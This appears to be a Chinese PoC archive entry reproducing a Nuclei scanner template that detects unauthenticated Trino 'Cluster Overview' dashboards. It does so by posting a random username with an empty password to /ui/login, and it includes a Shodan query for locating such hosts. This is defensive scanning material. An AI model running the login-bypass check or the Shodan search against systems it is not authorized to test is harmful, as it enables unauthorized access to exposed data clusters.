---
title: 'unauth-cluster-trino: Cluster Overview - Unauthenticated Dashboard Exposure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: cluster-trino
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/cluster-panel.yaml
biupoc_url: https://poc.biu.life/ti/mURCAiR1bW2mggyjzOjhSX62ogd5VdqSd3rrxahWypJ5jFk6Op3s4ov8IQwPhT8e6gnYqt6brrx2bPuUKyGTVl1EQijJiMOch0WlmuDOBAClWmPxIaszHSt8BQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposed-panels/cluster-trino-panel.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates
- https://trino.io/docs/current/security/overview.html
- https://github.com/projectdiscovery/nuclei-templates/releases
---

# unauth-cluster-trino: Cluster Overview - Unauthenticated Dashboard Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mURCAiR1bW2mggyjzOjhSX62ogd5VdqSd3rrxahWypJ5jFk6Op3s4ov8IQwPhT8e6gnYqt6brrx2bPuUKyGTVl1EQijJiMOch0WlmuDOBAClWmPxIaszHSt8BQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：cluster-trino
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cluster Overview dashboard is exposed.

## PoC

```yaml
id: unauth-cluster-trino

info:
  name: Cluster Overview - Unauthenticated Dashboard Exposure
  author: tess
  severity: medium
  description: Cluster Overview dashboard is exposed.
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.title:"Cluster Overview - Trino"
  tags: cluster,unauth,trino,misconfig,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/ui/login"

    headers:
      Content-Type: application/x-www-form-urlencoded

    body: |
      username={{randstr}}&password=&redirectPath=
    redirects: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Cluster Overview'
          - 'Query Details'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502200c9f8ff091a3c19c0fb4a055de7a3aa585297eb7cb08b34cfaa95e17e9ac598a022100a07b40bda7bf92006c4c7f60a2fe057832fe130715511c14d048c7b057ebac11:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unauth-cluster-trino-cluster-overview-unauthenticated-dashboard-exposure.yaml`](../../pocs/2025/2025_unauth-cluster-trino-cluster-overview-unauthenticated-dashboard-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/cluster-panel.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposed-panels/cluster-trino-panel.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates
- https://trino.io/docs/current/security/overview.html
- https://github.com/projectdiscovery/nuclei-templates/releases
